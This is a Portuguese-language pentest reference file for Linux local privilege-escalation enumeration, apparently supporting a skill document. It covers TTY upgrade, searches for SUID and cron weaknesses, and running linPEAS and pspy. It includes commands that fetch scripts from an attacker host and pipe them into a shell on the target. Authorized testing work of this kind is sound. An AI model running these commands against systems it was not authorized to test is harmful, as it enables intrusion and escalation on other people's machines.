# Enumeração para elevação local em Linux: comandos

Serve aos passos 2 a 4 do `SKILL.md`.

## Shell sem TTY

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'     # depois: Ctrl-Z, `stty raw -echo; fg`, `export TERM=xterm`
```

## Leitura inicial

```bash
id                                    # grupos: docker, lxd, disk, shadow, adm, sudo
sudo -n -l 2>&1                       # -n: nunca pede senha; "a password is required" não é tentativa
uname -a; cat /etc/os-release
sudo -V | head -1; pkexec --version 2>/dev/null
```

## Manual mínima

```bash
find / -xdev -perm -4000 -type f 2>/dev/null          # SUID
find / -xdev -perm -2000 -type f 2>/dev/null          # SGID
getcap -r / 2>/dev/null                               # capabilities
cat /etc/crontab; ls -la /etc/cron.d /etc/cron.hourly /etc/cron.daily 2>/dev/null
crontab -l 2>/dev/null
systemctl list-timers --all 2>/dev/null
ss -tlnp 2>/dev/null                                  # serviços em escuta, inclusive loopback
ls -la /etc/passwd /etc/shadow /etc/sudoers /etc/sudoers.d 2>/dev/null
find /etc/systemd/system /lib/systemd/system -writable -type f 2>/dev/null
find / -xdev -type s -writable 2>/dev/null            # sockets Unix graváveis
cat /etc/exports 2>/dev/null
mount | grep -E 'nosuid|noexec' | awk '{print $3, $6}'   # onde SUID e execução não valem
```

`-xdev` mantém a busca no sistema de arquivos raiz e evita percorrer shares de rede montados, que podem ser de terceiros.

Comparar a lista SUID com o padrão: `dpkg -S <caminho>` ou `rpm -qf <caminho>` diz se o binário pertence a um pacote; o que não pertence a nenhum, ou tem data de modificação diferente do pacote, é o candidato.

## linPEAS

Sirva a partir da máquina de ataque; o alvo não precisa de saída para a internet, e nenhum binário de origem desconhecida entra nele.

```bash
# na máquina de ataque, no diretório que contém linpeas.sh (no Kali: pacote peass, /usr/share/peass/linpeas/)
python3 -m http.server 8000 --bind <ip_da_interface_do_alvo>
```

```bash
# no alvo, sem gravar o script em disco:
curl -s http://<atacante>:8000/linpeas.sh | sh | tee /dev/shm/pt-<id>-linpeas.out
# depois de trazer a saída:
rm /dev/shm/pt-<id>-linpeas.out
```

- Sem opções, o linPEAS não tenta senhas. `-a` liga todas as checagens, entre elas força bruta de `su` com senhas comuns: só com o saldo do contrato cobrindo.
- `-s` reduz o tempo e o ruído pulando checagens lentas; `-o <seções>` roda só as seções pedidas.
- A saída contém senhas e chaves que ele encontrar: é dado do cliente, trate conforme "Dados e credenciais".
- Encerre o servidor HTTP ao terminar; ele é porta aberta na máquina de ataque.

## pspy

Mostra processos de todos os usuários sem root, inclusive tarefas de cron com a linha de comando completa.

```bash
# enviado como o linPEAS; precisa ser gravado para executar
curl -s http://<atacante>:8000/pspy64 -o /dev/shm/pt-<id>-pspy && chmod +x /dev/shm/pt-<id>-pspy
timeout 15m /dev/shm/pt-<id>-pspy -pf -i 1000 | tee /dev/shm/pt-<id>-pspy.out
rm /dev/shm/pt-<id>-pspy /dev/shm/pt-<id>-pspy.out
```

Observe por um período que cubra o intervalo das tarefas (ao menos uma virada de hora cheia para tarefas horárias). Se `/dev/shm` estiver montado com `noexec`, use outro diretório gravável e registre.

Sem enviar binário, uma aproximação:

```bash
while :; do ps -eo pid,user,lstart,cmd --sort=start_time | tail -5; sleep 1; done
```

Perde processos de vida curta; ausência de tarefa aqui não é evidência de ausência.
